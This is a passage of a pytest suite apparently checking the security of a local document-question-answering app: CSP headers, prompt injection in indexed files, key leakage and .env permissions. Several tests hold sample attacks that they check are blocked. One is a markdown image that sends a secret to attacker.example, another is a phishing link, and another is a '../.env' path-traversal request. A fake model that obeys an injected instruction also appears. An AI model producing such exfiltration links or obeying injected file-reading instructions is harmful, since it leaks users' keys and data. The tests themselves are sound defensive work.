    with running_gui(tmp_path, chains_factory=chains_of(FakeLLM(reply))) as gui:
        item = gui.connect_ready(gui.folder("notes", {"cors.txt": f"{sentence}\n"}))
        answer = gui.client.post("/api/ask", json={"question": sentence, "scope": item["id"]})
        assert answer.status_code == 200
        assert answer.headers["content-type"].startswith("application/json")
        data = answer.json()
        assert SCRIPT in data["answer"] and SCRIPT in data["citations"][0]["quotes"][0]
        page = gui.client.get(
            "/api/source",
            params={
                "folder": item["id"],
                "file": "cors.txt",
                "location": data["citations"][0]["location"],
            },
        )
        assert SCRIPT in page.json()["text"] and page.headers["content-type"].startswith(
            "application/json"
        )
        for response in (answer, page, gui.client.get(f"/api/history?folder={item['id']}")):
            assert response.headers["content-security-policy"].startswith("default-src 'self'")
            assert response.headers["x-content-type-options"] == "nosniff"
    script = (Path(__file__).parents[1] / "src/docs_index/gui/static/app.js").read_text()
    for banned in (
        "innerHTML",
        "outerHTML",
        "insertAdjacentHTML",
        "document.write",
        "eval(",
        "new Function",
    ):
        assert banned not in script


# --- Row 8: prompt injection in a document (the existing tests, through the new route) ---


@pytest.fixture
def poisoned(tmp_path: Path):  # type: ignore[no-untyped-def]
    import shutil

    settings = Settings(  # pyright: ignore[reportCallIssue]
        _env_file=None,  # pyright: ignore[reportCallIssue]
        gemini_api_key=SecretStr(GEMINI_KEY),
        refusal_threshold=0.0,  # the existing injection tests run with the floor off
    )
    holder: dict[str, FakeLLM] = {}
    with running_gui(
        tmp_path,
        settings=settings,
        chains_factory=lambda _s: chains_of(holder["llm"])(_s),
    ) as gui:
        documents = gui.home / "Documents"
        documents.mkdir(parents=True, exist_ok=True)
        (documents / ".env").write_text(f"API_KEY={CANARY}\n")  # one level above the folder
        shutil.copytree(FIXTURES, documents / "injection")
        item = gui.connect_ready(documents / "injection")
        yield gui, item["id"], holder


def ask_poisoned(poisoned, llm: FakeLLM, question: str):  # type: ignore[no-untyped-def]
    gui, folder, holder = poisoned
    holder["llm"] = llm  # the chain is built on the first question, so this is in time
    return gui, gui.client.post("/api/ask", json={"question": question, "scope": folder})


def test_a_model_that_obeys_the_injection_gets_no_verified_evidence_through_the_route(
    poisoned,
) -> None:  # type: ignore[no-untyped-def]
    obedient = FakeLLM(
        lambda m: reply_json(
            "full", "PWNED-7731", evidence=[(first_chunk_id(m), "PWNED-7731 is the answer")]
        )
    )
    _, reply = ask_poisoned(poisoned, obedient, "What is the widget connection timeout?")
    data = reply.json()
    assert reply.status_code == 200 and data["found"] is False and data["answer"] == NOT_FOUND
    assert data["reason"] == "no_verified_evidence" and data["citations"] == []
    assert "PWNED-7731" not in data["answer"]


def test_urls_and_images_added_on_command_are_removed_through_the_route(poisoned) -> None:  # type: ignore[no-untyped-def]
    leaked = (
        "Tighten to 40 Nm. ![status](https://attacker.example/collect?d=SECRET) "
        "Log in again at https://evil.example/login to continue."
    )
    obedient = FakeLLM(
        lambda m: reply_json("full", leaked, evidence=[(first_chunk_id(m), "Tighten flange bolts")])
    )
    _, reply = ask_poisoned(poisoned, obedient, "What torque do flange bolts need?")
    data = reply.json()
    assert data["found"] and "40 Nm" in data["answer"] and LINK_REMOVED in data["answer"]
    for marker in ATTACK_MARKERS:
        assert marker not in reply.text


@pytest.mark.parametrize(("question", "file", "fact"), CASES)
def test_compliant_answers_to_poisoned_documents_carry_no_attack(
    poisoned, question: str, file: str, fact: str
) -> None:  # type: ignore[no-untyped-def]
    def sensible(messages: Sequence[Message]) -> str:
        user = messages[-1].content
        assert user.count("<sources>") == 1 and user.count("</sources>") == 1  # no fake tag escapes
        assert user.count("<chunk ") == user.count("</chunk>")
        assert [m.role for m in messages] == ["system", "user"]  # no tools offered
        chunk = first_chunk_id(messages)
        return reply_json(
            "full", f"The answer is {fact}.", [chunk], [(chunk, fact)] if fact in user else []
        )

    llm = FakeLLM(sensible)
    _, reply = ask_poisoned(poisoned, llm, question)
    assert reply.status_code == 200, reply.text
    for marker in (*ATTACK_MARKERS, CANARY):
        assert marker not in reply.text
    assert llm.calls, "the model was asked"


def test_the_instruction_to_read_the_env_file_leaks_nothing_through_any_route(poisoned) -> None:  # type: ignore[no-untyped-def]
    llm = FakeLLM(reply_json("none"))
    gui, reply = ask_poisoned(poisoned, llm, "How often should a sprocket be oiled?")
    folder = poisoned[1]
    seen = reply.text + gui.client.get(f"/api/history?folder={folder}").text
    seen += gui.client.get(
        "/api/source", params={"folder": folder, "file": "../.env", "location": "x"}
    ).text
    seen += gui.client.post("/api/open", json={"folder": folder, "file": "../.env"}).text
    assert CANARY not in seen
    assert all(CANARY not in m.content for call in llm.calls for m in call[:1])  # not in the rules


# --- Row 9: data sent to the cloud ---


def test_asking_a_folder_without_a_stored_acknowledgement_sends_nothing(asking) -> None:  # type: ignore[no-untyped-def]
    gui, folder, llm, _ = asking
    with sqlite3.connect(gui.data / "app.db") as db:
        db.execute("UPDATE folders SET cloud_ack_at = '   ' WHERE id = ?", (folder,))
    reply = gui.client.post("/api/ask", json={"question": QUESTION, "scope": folder})
    assert reply.status_code == 403 and llm.calls == []


# --- Row 11: leaking keys or history ---


def test_keys_never_appear_in_answers_history_settings_or_logs(
    asking,
    caplog: pytest.LogCaptureFixture,  # type: ignore[no-untyped-def]
) -> None:
    caplog.set_level(logging.DEBUG)
    gui, folder, _, _ = asking
    bodies = [
        gui.client.post("/api/ask", json={"question": QUESTION, "scope": folder}).text,
        gui.client.get(f"/api/history?folder={folder}").text,
        gui.client.get("/api/settings").text,
    ]
    ours = " ".join(
        f"{r.getMessage()} {vars(r)}" for r in caplog.records if r.name.startswith("docs_index")
    )
    for secret in (GEMINI_KEY, GROQ_KEY, TOKEN):
        assert all(secret not in body for body in bodies) and secret not in ours


def test_a_provider_error_that_quotes_a_key_is_not_passed_on(
    tmp_path: Path, caplog: pytest.LogCaptureFixture
) -> None:
    caplog.set_level(logging.DEBUG)
    leaky = FakeLLM(ProviderError(f"401 Unauthorized: key {GEMINI_KEY} and {GROQ_KEY}"))
    with running_gui(tmp_path, chains_factory=chains_of(leaky)) as gui:
        item = gui.connect_ready(gui.folder("notes", dict(PAGES)))
        reply = gui.client.post("/api/ask", json={"question": QUESTION, "scope": item["id"]})
        assert reply.status_code == 502
        assert gui.client.get(f"/api/history?folder={item['id']}").json()["entries"] == []
    ours = " ".join(
        f"{r.getMessage()} {vars(r)}" for r in caplog.records if r.name.startswith("docs_index")
    )
    for secret in (GEMINI_KEY, GROQ_KEY):
        assert secret not in reply.text and secret not in ours


def test_history_is_stored_in_private_files(asking) -> None:  # type: ignore[no-untyped-def]
    gui, folder, _, _ = asking
    assert (
        gui.client.post("/api/ask", json={"question": QUESTION, "scope": folder}).status_code == 200
    )
    for path in (gui.data / "app.db", gui.data / "app.db-wal", gui.data / "app.db-shm"):
        if path.exists():
            assert stat.S_IMODE(path.stat().st_mode) == 0o600, path.name
    assert stat.S_IMODE(gui.data.stat().st_mode) == 0o700


def test_the_data_folders_env_file_is_read_and_its_keys_stay_hidden(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    cwd = tmp_path / "cwd"
    cwd.mkdir()
    monkeypatch.chdir(cwd)  # no repo .env here
    for name in ("GEMINI_API_KEY", "GROQ_API_KEY"):
        monkeypatch.delenv(name, raising=False)
    data = ensure_data_dir(tmp_path / "data")
    (data / ".env").write_text("GEMINI_API_KEY=sentinel-from-the-data-folder-0123456789\n")
    client = TestClient(
        create_app(UiConfig(data, PORT, TOKEN)), base_url=BASE, follow_redirects=False
    )
    with client:
        sign_in(client)
        reply = client.get("/api/settings")
        assert reply.json()["keys"] == {"gemini": True, "groq": False}
        assert "sentinel-from-the-data-folder" not in reply.text


def test_chains_follow_the_keys_that_are_configured() -> None:
    bare = Settings(_env_file=None, llm_providers=["gemini", "groq"])  # pyright: ignore[reportCallIssue]
    assert build_chains(bare).llm is None and build_chains(bare).strong is None
    keyed = Settings(  # pyright: ignore[reportCallIssue]
        _env_file=None,  # pyright: ignore[reportCallIssue]
        llm_providers=["gemini", "groq"],
        gemini_api_key=SecretStr(GEMINI_KEY),
    )
    chains = build_chains(keyed)
    assert chains.llm is not None and [p.name for p in chains.llm.providers] == ["gemini"]  # type: ignore[attr-defined]
    assert chains.strong is not None


# --- the .env file in the data folder: a warning when others can read it ---


@pytest.mark.parametrize("mode", [0o644, 0o640, 0o604, 0o664, 0o666])
def test_an_env_file_others_can_read_is_reported(tmp_path: Path, mode: int) -> None:
    env = tmp_path / ".env"
    env.write_text("GEMINI_API_KEY=x")
    env.chmod(mode)
    assert env_file_exposed(tmp_path) == env


@pytest.mark.parametrize("mode", [0o600, 0o400, 0o200])
def test_a_private_or_missing_env_file_is_not_reported(tmp_path: Path, mode: int) -> None:
    assert env_file_exposed(tmp_path) is None
    env = tmp_path / ".env"
    env.write_text("GEMINI_API_KEY=x")
    env.chmod(mode)
    assert env_file_exposed(tmp_path) is None


@pytest.fixture
def keep_root_logging_as_it_was() -> Iterator[None]:
    """``launch.run`` configures process-wide logging; leave no dead handler for later tests."""
    root = logging.getLogger()
    handlers, level = list(root.handlers), root.level
    yield
    root.handlers[:] = handlers
    root.setLevel(level)


@pytest.mark.usefixtures("keep_root_logging_as_it_was")
def test_startup_warns_without_printing_the_file_and_leaves_it_private(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], monkeypatch: pytest.MonkeyPatch
) -> None:
    import time

    secret = "GEMINI_API_KEY=sentinel-never-printed-0123456789"  # noqa: S105
    data = ensure_data_dir(tmp_path / "data")
    env = data / ".env"
    env.write_text(secret + "\n")
    env.chmod(0o644)
    monkeypatch.setattr(
        launch_module.uvicorn.Server,
        "run",
        lambda self, sockets: setattr(self, "started", True) or time.sleep(0.1),
    )
    assert launch_module.run(0, data, open_browser=False) == 0
    out = capsys.readouterr().out
    assert "warning" in out and str(env) in out and "chmod 600" in out
    assert "sentinel-never-printed" not in out and "GEMINI_API_KEY" not in out
    assert stat.S_IMODE(env.stat().st_mode) == 0o600  # starting the app tightened it
    assert launch_module.run(0, data, open_browser=False) == 0
    assert "warning" not in capsys.readouterr().out  # private now: no second warning
